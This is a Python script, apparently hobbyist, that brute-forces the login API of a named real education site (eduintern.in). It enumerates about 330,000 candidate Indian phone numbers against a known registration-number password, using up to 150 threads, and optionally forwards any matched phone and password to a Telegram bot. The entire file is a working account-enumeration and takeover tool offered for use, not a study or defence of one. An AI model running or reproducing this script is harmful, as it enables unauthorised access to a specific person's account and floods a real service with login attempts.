# language: Python, file: edu_intern_final_brute.py
# Dependencies: requests

import requests
import concurrent.futures
import sys
import os
import time
from requests.exceptions import ConnectionError, Timeout, RequestException

# --- TELEGRAM CONFIG (Optional) ---
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE" 
CHAT_ID = "YOUR_CHAT_ID_HERE"
# -----------------------------------

# Colors for Terminal
C_GREEN = '\033[92m'
C_RED = '\033[91m'
C_YELLOW = '\033[93m'
C_CYAN = '\033[96m'
C_PURPLE = '\033[95m'
C_BOLD = '\033[1m'
C_RESET = '\033[0m'

GROUP_1 = ["62", "80", "90", "70", "93", "95", "96", "97", "98", "99", "60"]
GROUP_2 = ["72", "73", "74", "75", "76", "77", "78", "79", "81", "82", "83"]
GROUP_3 = ["63", "64", "66", "84", "85", "86", "87", "88", "89", "91", "92"]

ALL_GROUPS = GROUP_1 + GROUP_2 + GROUP_3

is_found = False
total_scanned = 0
total_combos = 0

current_group = ""
current_group_index = 0
total_groups = len(ALL_GROUPS)

session = requests.Session()
adapter = requests.adapters.HTTPAdapter(pool_connections=500, pool_maxsize=500)
session.mount('https://', adapter)

def send_telegram_msg(text):
    if "YOUR_BOT_TOKEN" in BOT_TOKEN: return
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": text}, timeout=5)
    except:
        pass

def is_fake_pattern(middle_4):
    if len(set(middle_4)) == 1: return True
    sequences = ["1234", "2345", "3456", "4567", "5678", "6789", 
                 "9876", "8765", "7654", "6543", "5432", "4321"]
    if middle_4 in sequences: return True
    for i in range(len(middle_4) - 2):
        if middle_4[i] == middle_4[i+1] == middle_4[i+2]:
            return True
    if middle_4.startswith('0') or middle_4.endswith('0'):
        return True
    return False

def check_number(phone, reg_no):
    global is_found, total_scanned
    
    if is_found: return False
    
    while True:
        if is_found: return False
        
        try:
            r = session.post("https://www.eduintern.in/api/auth/login", 
                             json={"phone": phone, "password": reg_no}, 
                             headers={"Content-Type": "application/json", "Connection": "keep-alive"}, 
                             timeout=10)
            
            total_scanned += 1

            # Screen clear every 1000 scans
            if total_scanned % 1000 == 0:
                os.system('cls' if os.name == 'nt' else 'clear')
                print(f"{C_PURPLE}{'='*60}")
                print(f"{C_BOLD}🔄 CURRENT GROUP: {C_CYAN}{current_group} {C_YELLOW}({current_group_index}/{total_groups})")
                print(f"{C_BOLD}⏳ REMAINING GROUPS: {C_RED}{total_groups - current_group_index}")
                print(f"{C_BOLD}📊 TOTAL SCANNED: {C_GREEN}{total_scanned}{C_RESET}/{total_combos}")
                print(f"{C_PURPLE}{'='*60}{C_RESET}\n")

            if r.status_code == 200:
                if not is_found:
                    is_found = True
                    print(f"\n{C_GREEN}{'='*60}")
                    print(f"{C_BOLD}✅ MATCH FOUND! BHAI NUMBER MIL GAYA! ✅")
                    print(f"{'='*60}")
                    print(f"📞 {C_CYAN}Phone:{C_RESET} {phone}")
                    print(f"🔑 {C_CYAN}Password:{C_RESET} {reg_no}")
                    print(f"{C_GREEN}{'='*60}{C_RESET}\n")
                    send_telegram_msg(f"MATCH FOUND!\nPassword: {reg_no}\nPhone: {phone}")
                    os._exit(0)
            else:
                # Colored output for normal checks
                print(f"{C_CYAN}[{total_scanned}/{total_combos}]{C_RESET} {C_YELLOW}Group: {current_group}{C_RESET} | {C_BOLD}Checked:{C_RESET} {phone} - {C_RED}Status: {r.status_code}{C_RESET}", flush=True)
            
            return True
            
        except (ConnectionError, Timeout, RequestException):
            print(f"{C_RED}[NETWORK ERROR] {phone} - Retrying in 5 seconds...{C_RESET}", flush=True)
            time.sleep(5) 
            continue
            
        except Exception:
            time.sleep(2)
            continue

def process_series(series, reg_no, last4, threads):
    global is_found, total_scanned, total_combos, current_group, current_group_index
    
    current_group = series
    current_group_index = ALL_GROUPS.index(series) + 1
    
    valid_middles = [f"{i:04d}" for i in range(10000) if not is_fake_pattern(f"{i:04d}")]
    
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{C_PURPLE}{'='*60}")
    print(f"{C_BOLD}🚀 STARTING NEW GROUP: {C_CYAN}{current_group} {C_YELLOW}({current_group_index}/{total_groups})")
    print(f"{C_BOLD}REMAINING GROUPS: {C_RED}{total_groups - current_group_index}")
    print(f"{C_BOLD}TOTAL SCANNED SO FAR: {C_GREEN}{total_scanned}{C_RESET}/{total_combos}")
    print(f"{C_PURPLE}{'='*60}{C_RESET}\n")
        
    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as executor:
        futures = {executor.submit(check_number, f"{series}{m}{last4}", reg_no): m for m in valid_middles}
        
        for future in concurrent.futures.as_completed(futures):
            if is_found:
                break

def start_scan(reg_no, last4, threads):
    global is_found, total_combos, total_scanned
    is_found = False
    total_scanned = 0
    
    valid_middles_count = sum(1 for i in range(10000) if not is_fake_pattern(f"{i:04d}"))
    total_combos = valid_middles_count * len(ALL_GROUPS)
    
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{C_PURPLE}{'='*60}")
    print(f"{C_BOLD}Starting Scan - Total Combos: {C_GREEN}{total_combos}{C_RESET}")
    print(f"{C_PURPLE}{'='*60}{C_RESET}\n")

    for series in ALL_GROUPS:
        if is_found:
            break
        process_series(series, reg_no, last4, threads)
    
    if not is_found:
        print(f"\n{C_RED}{C_BOLD}❌ NO MATCH FOUND! Data match nahi hua.{C_RESET}")

if __name__ == "__main__":
    os.system('cls' if os.name == 'nt' else 'clear')
    
    # Hacker Style ASCII Art
    print(f"{C_GREEN}{C_BOLD}")
    print("  _____ _____  _    _   _______ _____ _______ _____  ")
    print(" |  ___|  _  || |  | | |__   __|  ___|__   __|  __ \\ ")
    print(" | |__ | | | || |  | |    | |  | |__    | |  | |__) |")
    print(" |  __|| | | || |  | |    | |  |  __|   | |  |  _  / ")
    print(" | |___| |_| || |__| |    | |  | |___   | |  | | \\ \\ ")
    print(" |_____|_____/ \\____/     |_|  |_____|  |_|  |_|  \\_\\")
    print(f"{C_RESET}")
    print(f"{C_CYAN}======================================================{C_RESET}")
    print(f"{C_YELLOW}           Fast API Scanner - V1.0           {C_RESET}")
    print(f"{C_CYAN}======================================================{C_RESET}\n")
    
    reg = input(f"{C_BOLD}Enter Password (Reg No): {C_RESET}").strip()
    last4 = input(f"{C_BOLD}Enter Last 4 Digits: {C_RESET}").strip()
    
    if len(last4) != 4 or not last4.isdigit():
        print(f"{C_RED}Invalid last 4 digits!{C_RESET}")
        sys.exit()

    print(f"\n{C_YELLOW}Select Threads Speed:{C_RESET}")
    print(f"{C_CYAN}1.{C_RESET} 30  (Safe)")
    print(f"{C_CYAN}2.{C_RESET} 50  (Fast)")
    print(f"{C_CYAN}3.{C_RESET} 100 (Rocket)")
    print(f"{C_CYAN}4.{C_RESET} 150 (Insane)")
    
    choice = input(f"\n{C_BOLD}Enter choice (1-4): {C_RESET}").strip()
    thread_map = {"1": 30, "2": 50, "3": 100, "4": 150}
    threads = thread_map.get(choice, 50)
    
    start_scan(reg, last4, threads)